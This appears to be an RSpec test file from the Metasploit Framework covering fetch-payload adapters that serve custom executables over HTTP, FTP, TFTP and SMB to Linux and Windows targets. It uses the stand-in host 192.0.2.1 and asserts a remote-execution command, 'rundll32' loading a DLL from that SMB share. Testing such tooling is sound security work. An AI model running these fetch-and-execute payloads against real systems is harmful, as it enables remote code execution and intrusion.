require 'spec_helper'
require 'rex/peparsey'

RSpec.describe 'custom executable payloads' do
  include_context 'Msf::Simple::Framework#modules loading'

  def configure_fetch(payload, template_name)
    payload.datastore.merge!(
      'PAYLOADFILE' => File.join(Msf::Config.data_directory, 'templates', template_name),
      'FETCH_SRVHOST' => '192.0.2.1',
      'FETCH_URIPATH' => 'custom-test',
      'FETCH_PIPE' => false,
      'DisablePayloadHandler' => false
    )
    payload.datastore['FETCH_COMMAND'] = 'CURL' if payload.options['FETCH_COMMAND']&.enums&.include?('CURL')
    payload.datastore['FETCH_SRVPORT'] = 21 if payload.fetch_protocol == 'FTP'
    payload.datastore['FETCH_SRVPORT'] = 69 if payload.fetch_protocol == 'TFTP'
    payload.datastore['FETCH_FILELESS'] = 'none' if payload.options.key?('FETCH_FILELESS')
  end

  describe 'registration' do
    let(:linux_architectures) { %w[aarch64 armbe armle loongarch64 mips64 mipsbe mipsle ppc ppc64 riscv32le riscv64le x64 x86] }
    let(:fixed_adapter_names) do
      %w[http https ftp tftp].product(linux_architectures).map { |protocol, architecture| "cmd/linux/#{protocol}/#{architecture}" } +
        %w[http https ftp].product(%w[x86 x64 aarch64]).map { |protocol, architecture| "cmd/windows/#{protocol}/#{architecture}" } +
        %w[tftp smb].product(%w[x64 aarch64]).map { |protocol, architecture| "cmd/windows/#{protocol}/#{architecture}" }
    end

    it 'registers every fixed-architecture fetch variant and excludes multi' do
      adapter_names = fixed_adapter_names + %w[cmd/linux/http/multi cmd/linux/https/multi]
      expect_to_load_module_ancestors(
        module_type: 'payload',
        modules_path: modules_path,
        ancestor_reference_names: ['singles/custom'] + adapter_names.map { |name| "adapters/#{name}" }
      )
      framework.payloads.recalculate

      expect(framework.payloads.keys.grep(%r{\Acmd/(?:linux|windows)/[^/]+/[^/]+/custom\z})).to match_array(
        fixed_adapter_names.map { |name| "#{name}/custom" }
      )
    end
  end

  [
    ['cmd/linux/http/x64', 'template_x64_linux.bin'],
    ['cmd/linux/https/aarch64', 'template_aarch64_linux.bin'],
    ['cmd/linux/ftp/mipsbe', 'template_mipsbe_linux.bin'],
    ['cmd/linux/tftp/riscv64le', 'template_riscv64le_linux.bin'],
    ['cmd/windows/http/x86', 'template_x86_windows.exe'],
    ['cmd/windows/https/aarch64', 'template_aarch64_windows.exe'],
    ['cmd/windows/ftp/x64', 'template_x64_windows.exe'],
    ['cmd/windows/tftp/aarch64', 'template_aarch64_windows.exe'],
    ['cmd/windows/smb/x64', 'template_x64_windows.dll'],
    ['cmd/windows/smb/aarch64', 'template_aarch64_windows.dll']
  ].each do |adapter_name, template_name|
    context "with #{adapter_name}/custom" do
      subject(:payload) do
        load_and_create_module(
          module_type: 'payload',
          reference_name: "#{adapter_name}/custom",
          ancestor_reference_names: ["adapters/#{adapter_name}", 'singles/custom']
        )
      end

      before { configure_fetch(payload, template_name) }

      it 'generates a command payload that serves the supplied file unchanged', :aggregate_failures do
        command = payload.generate_complete
        resource = payload.instance_variable_get(:@srv_resources).first

        expect(command).not_to be_empty
        expect(payload.arch).to contain_exactly(ARCH_CMD)
        expect(payload.handler_klass).to eq(Msf::Handler::None)
        expect(payload.datastore['DisablePayloadHandler']).to be(false)
        expect(payload.options.keys.grep(/\A(?:EXE|MSI)::/)).to be_empty
        expect(resource[:opts][:dynamic_arch]).to be(false)
        expect(resource[:data]).to eq(File.binread(payload.datastore['PAYLOADFILE']))
      end
    end
  end

  describe 'standalone custom payload' do
    subject(:payload) do
      load_and_create_module(
        module_type: 'payload',
        reference_name: 'custom',
        ancestor_reference_names: ['singles/custom']
      )
    end

    it 'retains the architecture-neutral source used for composition' do
      expect(payload.arch).to contain_exactly(ARCH_ANY)
    end
  end

  describe 'existing custom shellcode stage' do
    subject(:payload) do
      load_and_create_module(
        module_type: 'payload',
        reference_name: 'windows/x64/custom/reverse_tcp',
        ancestor_reference_names: ['stages/windows/x64/custom', 'stagers/windows/x64/reverse_tcp', 'singles/custom']
      )
    end

    it 'keeps SHELLCODE_FILE independent of the custom executable payload', :aggregate_failures do
      path = File.join(Msf::Config.data_directory, 'templates', 'template_x64_linux.bin')
      payload.datastore['SHELLCODE_FILE'] = path

      expect(payload.stage_payload).to eq(File.binread(path))
      expect(payload.options).not_to have_key('PAYLOADFILE')
    end
  end

  [
    ['x64', Rex::PeParsey::PeBase::IMAGE_FILE_MACHINE_AMD64],
    ['aarch64', Rex::PeParsey::PeBase::IMAGE_FILE_MACHINE_ARM64]
  ].each do |architecture, machine|
    context "with the existing Windows #{architecture} SMB exec payload" do
      subject(:payload) do
        load_and_create_module(
          module_type: 'payload',
          reference_name: "cmd/windows/smb/#{architecture}/exec",
          ancestor_reference_names: ["adapters/cmd/windows/smb/#{architecture}", "singles/windows/#{architecture}/exec"]
        )
      end

      before do
        payload.datastore.merge!(
          'CMD' => 'cmd.exe /c exit 0',
          'FETCH_SRVHOST' => '192.0.2.1',
          'FETCH_URIPATH' => 'native-test'
        )
      end

      it 'continues generating and loading a DLL', :aggregate_failures do
        command = payload.generate_complete
        bytes = payload.instance_variable_get(:@srv_resources).first[:data]
        header = Rex::PeParsey::Pe.new_from_string(bytes).hdr.file

        expect(command).to eq('rundll32 \\\\192.0.2.1\\native-test\\test.dll,0')
        expect(header.Machine).to eq(machine)
        expect(header.Characteristics & 0x2000).not_to be_zero
      end
    end
  end
end
